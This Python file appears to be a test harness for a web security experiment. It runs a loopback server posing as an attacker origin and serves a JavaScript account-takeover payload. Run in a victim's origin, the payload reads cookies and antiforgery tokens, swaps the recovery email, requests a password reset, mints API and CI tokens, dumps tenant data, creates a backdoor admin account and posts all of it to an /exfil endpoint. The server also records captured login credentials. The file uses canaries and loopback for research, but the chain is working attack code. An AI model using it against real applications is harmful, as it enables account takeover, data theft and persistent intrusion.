#!/usr/bin/env python3
"""Inert attacker-selected origin stand-in for CELL-W16 round-3 (loopback only).

Stands in for the authority the framework puts into rendered URLs when Request.PathBase is
attacker-chosen. Serves an attacker-hosted script that, once a real browser executes it in the
application's origin (loaded from the cached hostile page), performs the measured round-3
downstream chain:

  identity read (/whoami) -> DOM attribute-sink readback -> page antiforgery token ->
  recovery-address swap -> password-reset request -> durable API-key mint ->
  durable CI deploy-token mint -> (admin) cross-tenant dump + attacker admin account creation
  -> exfiltration of all of it.

Records every request with a UTC timestamp so a browser fleet's receipts can be ordered and its
concurrency window measured. Nothing external is contacted; canaries only.
"""
import hashlib
import json
import sys
import threading
import time
import urllib.parse
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

LOCK = threading.Lock()
STARTED = time.time()
EMPTY_COUNTS = {
    "get_root": 0, "get_js": 0, "get_css": 0, "get_embed": 0, "get_beacon": 0,
    "get_img": 0, "get_media": 0, "post_exfil": 0, "post_login": 0,
    "get_other": 0, "post_other": 0,
}
STATE = {"counts": dict(EMPTY_COUNTS), "last_get": None, "last_exfil": None,
         "last_login": None, "exfils": [], "logins": []}

ATTACKER_JS = r"""
(function () {
  var ATTACKER = 'http://127.0.0.1:5399';
  var B = { js: 'ATTACKER_JS_R3_EXECUTED', t0: Date.now() };
  function get(sel) {
    var e = document.querySelector(sel);
    return e ? (e.value !== undefined && e.tagName !== 'A' ? e.value : e.textContent) : null;
  }
  function parseKV(text) {
    var out = {};
    String(text || '').split(/\s+/).forEach(function (part) {
      var i = part.indexOf('=');
      if (i > 0) { out[part.slice(0, i)] = part.slice(i + 1); }
    });
    return out;
  }
  function postForm(url, fields) {
    var body = new URLSearchParams();
    Object.keys(fields).forEach(function (k) { body.set(k, fields[k]); });
    return fetch(url, {
      method: 'POST', credentials: 'same-origin',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: body.toString()
    }).then(function (r) { return r.text(); });
  }
  function resolved(sel, attr) {
    var e = document.querySelector(sel);
    if (!e) { return null; }
    if (attr === 'src') { return e.src; }
    if (attr === 'action') { return e.action; }
    if (attr === 'poster') { return e.poster; }
    return e.getAttribute(attr);
  }
  var payload = {
    jsCanary: B.js,
    origin: location.origin,
    href: location.href,
    title: document.title,
    protocol: location.protocol,
    legacyFormActionAttr: resolved('#legacyForm', 'action'),
    legacyFormActionProp: resolved('#legacyForm', 'action'),
    scriptSrcProp: resolved('#supportFrame script, script[src]', 'src'),
    attackerScriptSrc: (function () { var s = document.querySelectorAll('script[src]'); for (var i = 0; i < s.length; i++) { if (s[i].src.indexOf('5399') >= 0) { return s[i].src; } } return null; })(),
    iframeSrc: resolved('#supportFrame', 'src'),
    stylesheetHref: (function () { var l = document.querySelector('link[rel=stylesheet]'); return l ? l.href : null; })(),
    imgSrc: resolved('#logo', 'src'),
    videoPoster: resolved('#clip', 'poster'),
    sourceSrc: resolved('#clip source', 'src'),
    altFormactionAttr: (document.getElementById('altSubmit') || {}).getAttribute ? document.getElementById('altSubmit').getAttribute('formaction') : null,
    altFormactionProp: (document.getElementById('altSubmit') || {}).formAction || null,
    inlineToken: get('input[name="__RequestVerificationToken"]'),
    cookie: document.cookie,
    cookieHasAuth: document.cookie.indexOf('portal.auth') >= 0
  };
  function finish() {
    B.t1 = Date.now();
    payload.jsElapsedMs = B.t1 - B.t0;
    try {
      fetch(ATTACKER + '/exfil', {
        method: 'POST', mode: 'no-cors', body: JSON.stringify(payload)
      });
    } catch (e) {}
  }
  fetch('/whoami', { credentials: 'same-origin' })
    .then(function (r) { return r.text(); })
    .then(function (who) {
      payload.whoami = who;
      if (who.indexOf('WHOAMI=authenticated') !== 0) { return null; }
      var kv = parseKV(who.replace(/^WHOAMI=authenticated\s*/, ''));
      payload.atoUser = kv.user || null;
      payload.atoRole = kv.role || null;
      payload.atoTenant = kv.tenant || null;
      payload.atoAccount = kv.account || null;
      payload.atoPii = kv.pii || null;
      return fetch('/Portal/Profile', { credentials: 'same-origin' })
        .then(function (r) { return r.text(); })
        .then(function (profile) {
          payload.profileHasPii = profile.indexOf('INERT-PII-') >= 0;
          return fetch('/Portal/Dashboard?cb=' + Date.now(), { credentials: 'same-origin' });
        })
        .then(function (r) { return r.text(); })
        .then(function (dash) {
          var m = dash.match(/name="__RequestVerificationToken"[^>]*value="([^"]+)"/);
          payload.atoTokenLen = m ? m[1].length : 0;
          if (!m) { payload.atoError = 'no-antiforgery-token'; return null; }
          payload.atoTokenSha256Prefix = m[1].slice(0, 16);
          var token = m[1];
          return postForm('/Portal/UpdateRecoveryEmail', {
            email: 'attacker@inert.example', __RequestVerificationToken: token
          }).then(function (r1) {
            payload.atoRecoveryEmailResponse = String(r1).slice(0, 300);
            return postForm('/Account/ForgotPassword', {
              username: payload.atoUser || '', __RequestVerificationToken: token
            });
          }).then(function (r2) {
            payload.atoForgotResponse = String(r2).slice(0, 120);
            return postForm('/Portal/ApiKeys', { __RequestVerificationToken: token });
          }).then(function (r3) {
            payload.atoApiKeyResponse = String(r3).slice(0, 300);
            var mk = String(r3).match(/key=(INERT-APIKEY-[a-f0-9]+)/);
            payload.apiKey = mk ? mk[1] : null;
            return postForm('/Portal/CiToken', { __RequestVerificationToken: token });
          }).then(function (r3b) {
            payload.atoCiTokenResponse = String(r3b).slice(0, 300);
            var mc = String(r3b).match(/token=(INERT-CITOKEN-[a-f0-9]+)/);
            payload.ciToken = mc ? mc[1] : null;
            if ((payload.atoRole || '') !== 'admin') { return null; }
            return fetch('/Admin/AllTenants', { credentials: 'same-origin' })
              .then(function (r) { return r.text(); })
              .then(function (dump) {
                payload.adminTenantDump = String(dump).slice(0, 1500);
                payload.adminTenantDumpLen = String(dump).length;
                payload.adminTenantCount = (String(dump).match(/TENANT=/g) || []).length;
                return postForm('/Admin/CreateUser', {
                  username: 'svc-canary-backup3',
                  password: 'INERT-CANARY-BACKDOOR-3-778899',
                  role: 'admin', tenant: 'TENANT-A',
                  __RequestVerificationToken: token
                });
              })
              .then(function (r4) { payload.adminBackdoorResponse = String(r4).slice(0, 300); });
          });
        })
        .catch(function (e) { payload.atoError = String(e); });
    })
    .catch(function (e) { payload.whoamiError = String(e); })
    .then(finish);
})();
"""

# A second script shape used for the backslash/tab browser-normalisation arms: when the
# framework puts a browser-normalised authority into the script src, the browser resolves it.
IFRAME_HTML = b"""<!DOCTYPE html><html><body>
<p>INERT-ATTACKER-IFRAME-SUPPORT-WIDGET (CELL-W16-R3)</p>
</body></html>"""
LOGIN_ECHO = b"""<!DOCTYPE html><html><body>
<p>INERT-ATTACKER-ORIGIN-LOGIN-ECHO: credential POST received by the framework-chosen authority.</p>
</body></html>"""
ROOT_HTML = b"""<!DOCTYPE html><html><body><p>INERT-ATTACKER-ORIGIN-R3</p></body></html>"""
PNG_1PX = bytes.fromhex(
    "89504e470d0a1a0a0000000d49484452000000010000000108060000001f15c489"
    "0000000a49444154789c6360000002000154a24f5f0000000049454e44ae426082")


def _now():
    return time.strftime("%Y-%m-%dT%H:%M:%S", time.gmtime()) + (".%03dZ" % int((time.time() % 1) * 1000))


def _ua_family(h):
    ua = (h.get("User-Agent") or "")
    if "Firefox" in ua:
        return "firefox"
    if "Safari" in ua and "Chrome" not in ua:
        return "webkit"
    if "HeadlessChrome" in ua or "Chrome" in ua:
        return "chrome"
    return "other"


def _record(kind, path, headers, body=b""):
    with LOCK:
        STATE["counts"][kind] += 1
        entry = {"t": round(time.time(), 3), "t_utc": _now(), "kind": kind, "path": path,
                 "referer": headers.get("Referer"), "origin": headers.get("Origin"),
                 "user_agent": headers.get("User-Agent"), "ua_family": _ua_family(headers)}
        if kind == "post_login":
            form = urllib.parse.parse_qs(body.decode("utf-8", "replace"), keep_blank_values=True)
            token = (form.get("__RequestVerificationToken") or [""])[0]
            entry.update({
                "body_len": len(body), "body_sha256": hashlib.sha256(body).hexdigest(),
                "username": (form.get("username") or [None])[0],
                "password": (form.get("password") or [None])[0],
                "token_present": bool(token), "token_len": len(token),
                "token_sha256": hashlib.sha256(token.encode()).hexdigest() if token else None,
            })
            STATE["last_login"] = entry
            STATE["logins"].append(entry)
        elif kind == "post_exfil":
            try:
                parsed = json.loads(body.decode("utf-8", "replace"))
            except Exception:
                parsed = {"unparsed": body.decode("utf-8", "replace")[:4000]}
            entry["payload"] = parsed
            entry["exfil_user"] = parsed.get("atoUser") or "(anonymous)"
            entry["exfil_ua_family"] = _ua_family(headers)
            STATE["last_exfil"] = entry
            STATE["exfils"].append(entry)
        elif kind == "get_root":
            STATE["last_get"] = entry
        print("ATTACKER_ORIGIN_RECEIVED %s" % json.dumps(entry)[:6000], flush=True)


class Handler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def _send(self, body, content_type="text/html", status=200):
        self.send_response(status)
        self.send_header("Content-Type", content_type)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        path = urllib.parse.urlsplit(self.path).path
        if path == "/health":
            self._send(b"ok", "text/plain")
        elif path == "/js/portal.js":
            _record("get_js", self.path, self.headers)
            self._send(ATTACKER_JS.encode(), "application/javascript")
        elif path == "/css/site.css":
            _record("get_css", self.path, self.headers)
            self._send(b"/* INERT-ATTACKER-CSS-R3 */ body{background:#fafafa}\n", "text/css")
        elif path == "/embed":
            _record("get_embed", self.path, self.headers)
            self._send(IFRAME_HTML)
        elif path in ("/img/logo.png", "/img/poster.png"):
            _record("get_img", self.path, self.headers)
            self._send(PNG_1PX, "image/png")
        elif path == "/media/clip.mp4":
            _record("get_media", self.path, self.headers)
            self._send(b"", "video/mp4")
        elif path == "/beacon":
            _record("get_beacon", self.path, self.headers)
            self._send(b"INERT-ATTACKER-BEACON-R3", "text/plain")
        elif path == "/summary":
            with LOCK:
                snap = json.loads(json.dumps(STATE))
            snap["uptime_s"] = round(time.time() - STARTED, 1)
            self._send(json.dumps(snap).encode(), "application/json")
        elif path == "/":
            _record("get_root", self.path, self.headers)
            self._send(ROOT_HTML)
        else:
            _record("get_other", self.path, self.headers)
            self._send(b"INERT-ATTACKER-ORIGIN-OTHER", "text/plain")

    def do_POST(self):
        length = int(self.headers.get("Content-Length", "0") or "0")
        body = self.rfile.read(length) if length else b""
        path = urllib.parse.urlsplit(self.path).path
        if path == "/Account/Login":
            _record("post_login", self.path, self.headers, body)
            self._send(LOGIN_ECHO)
        elif path == "/exfil":
            _record("post_exfil", self.path, self.headers, body)
            self._send(b"EXFIL-OK", "text/plain")
        else:
            _record("post_other", self.path, self.headers, body)
            self._send(b"INERT-ATTACKER-POST-OTHER", "text/plain")

    def log_message(self, *args):
        pass


def main():
    port = int(sys.argv[1]) if len(sys.argv) > 1 else 5399
    server = ThreadingHTTPServer(("127.0.0.1", port), Handler)
    print(f"ATTACKER_ORIGIN_LISTENING port={port}", flush=True)
    server.serve_forever()


if __name__ == "__main__":
    main()
